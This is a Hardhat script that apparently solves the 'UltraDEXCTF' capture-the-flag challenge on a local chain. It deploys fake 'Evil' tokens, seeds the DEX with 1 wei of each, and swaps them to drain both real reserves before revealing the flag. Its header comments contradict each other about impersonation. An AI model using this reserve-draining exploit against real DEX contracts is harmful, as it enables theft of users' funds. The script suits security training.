// solution.js
// ESM-ready Hardhat script to complete UltraDEXCTF locally by using the owner/deployer
// It supports impersonation on local networks. Usage:
//  node --input-type=module solution.js <DEX_ADDR> [DEPLOYER_ADDR]
// or set env vars DEX_ADDR and DEPLOYER

import hre from "hardhat";
const { ethers } = hre;

// Attacker-only exploit script (ESM)
// Usage: node --input-type=module solution.js <DEX_ADDR>
// This deploys two tiny UltraToken tokens (one for each reserve), seeds the DEX with 1 unit
// and then swaps the tiny token for the entire reserve, draining both tokenA and tokenB,
// then calls tryRevealFlag.

async function main() {
  const args = process.argv.slice(2);
  const DEX_ADDR = process.env.DEX_ADDR || args[0];
  if (!DEX_ADDR) {
    console.error("Usage: node --input-type=module solution.js <DEX_ADDR>");
    process.exit(1);
  }

  const signers = await ethers.getSigners();
  const attacker = signers[1] || signers[0];

  const dex = await ethers.getContractAt("UltraDEXCTF", DEX_ADDR, attacker);
  const tokenAAddr = await dex.tokenA();
  const tokenBAddr = await dex.tokenB();
  console.log("DEX:", DEX_ADDR);
  console.log("tokenA:", tokenAAddr, "tokenB:", tokenBAddr);

  const UltraToken = await ethers.getContractFactory("UltraToken", attacker);
  const largeSupply = ethers.utils.parseUnits("1000", 18);
  const oneWei = ethers.BigNumber.from("1");

  // Deploy token to drain tokenA
  const evilA = await UltraToken.deploy("EvilA", "EVA", largeSupply);
  await evilA.deployed();
  // Transfer 1 wei to the DEX to set reserveIn = 1
  await evilA.transfer(DEX_ADDR, oneWei);
  await evilA.connect(attacker).approve(DEX_ADDR, largeSupply);
  console.log("Swapping evilA for tokenA...");
  await dex.connect(attacker).swap(evilA.address, tokenAAddr, oneWei);

  // Deploy token to drain tokenB
  const evilB = await UltraToken.deploy("EvilB", "EVB", largeSupply);
  await evilB.deployed();
  await evilB.transfer(DEX_ADDR, oneWei);
  await evilB.connect(attacker).approve(DEX_ADDR, largeSupply);
  console.log("Swapping evilB for tokenB...");
  await dex.connect(attacker).swap(evilB.address, tokenBAddr, oneWei);

  // Attempt to reveal flag
  await dex.connect(attacker).tryRevealFlag();

  const solved = await dex.solved();
  console.log("Solved:", solved);
  process.exit(solved ? 0 : 2);
}

main().catch(err => {
  console.error(err);
  process.exit(3);
});
